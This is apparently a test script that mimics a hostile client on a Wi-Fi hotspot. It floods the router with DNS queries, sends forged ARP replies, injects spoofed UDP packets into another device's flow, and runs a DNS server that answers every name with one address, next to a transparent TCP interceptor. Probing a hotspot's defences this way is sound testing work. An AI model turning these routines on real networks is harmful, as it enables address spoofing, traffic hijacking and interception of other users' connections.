"""What a stranger on the hotspot may try, and a stand-in for another extension that takes over names and TCP.

names                  400 questions in 2 s to the router: how many are answered
arp ADDR               says five times to everybody that ADDR is at this card
port67 ADDR            a datagram to an internet server on the DHCP port
steal ADDR PORT DEST   sends into another device's running UDP flow, from its address and port
hold PORT DEST         that flow: a stream of small datagrams from DEST
other                  a name server on 1053 (every name is 198.18.0.5) and a transparent TCP server on 1602
"""
import select
import socket
import struct
import sys
import threading
import time


def datagrams(timeout, *bind):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    if bind:
        s.bind(bind)
    return s


def count(s, most=10**9):
    n = 0
    try:
        while n < most:
            s.recv(999)
            n += 1
    except OSError:
        pass
    return n


def names():
    s, n = datagrams(1), 0
    for i in range(400):
        name = b'\x03a%02x\0\0\1\0\1' % (i & 255)
        s.sendto(struct.pack('>H', i) + bytes.fromhex('01000001000000000000') + name, ('192.168.77.1', 53))
        time.sleep(0.005)
        while select.select([s], [], [], 0)[0]:
            s.recv(999)
            n += 1
    print('answers', n + count(s), 'of 400')


def arp(address):
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind(('wl0', 0x806))
    own = s.getsockname()[4]
    for target in ('192.168.77.200', address):
        body = struct.pack('>HHBBH', 1, 0x800, 6, 4, 2) + own + socket.inet_aton(address) + b'\xff' * 6 + socket.inet_aton(target)
        for _ in range(5):
            s.send(b'\xff' * 6 + own + b'\x08\x06' + body)


def port67(address):
    s = datagrams(1)
    s.sendto(b'x', (address, 67))
    print('answer' if count(s, 1) else 'nothing')


def steal(address, port, dest):
    s = datagrams(2, address, int(port))
    for _ in range(50):
        s.sendto(b'hi', (dest, 5000))
    print(count(s), 'answers back')


def hold(port, dest):
    s = datagrams(3, '0.0.0.0', int(port))
    s.sendto(b'stream', (dest, 5000))
    print(count(s, 60), 'of the stream')


def other():
    def tcp():
        s = socket.socket()
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.setsockopt(socket.SOL_IP, 19, 1)      # IP_TRANSPARENT
        s.bind(('0.0.0.0', 1602))
        s.listen(50)
        while True:
            c = s.accept()[0]
            c.recv(2000)
            body = b'via the other extension'
            c.sendall(b'HTTP/1.1 299 Other\r\nContent-Length: %d\r\nConnection: close\r\n\r\n' % len(body) + body)
            c.close()
    threading.Thread(target=tcp, daemon=True).start()
    s = datagrams(None, '0.0.0.0', 1053)
    while True:
        query, asker = s.recvfrom(1500)
        i = 12
        while query[i]:
            i += query[i] + 1
        data = bytes([198, 18, 0, 5]) if query[i + 2] == 1 else b''
        head = query[:2] + b'\x81\x80\0\1' + (b'\0\1' if data else b'\0\0') + b'\0\0\0\0' + query[12:i + 5]
        s.sendto(head + (b'\xc0\x0c\0\1\0\1\0\0\0\1\0\4' + data if data else b''), asker)


globals()[sys.argv[1]](*sys.argv[2:])
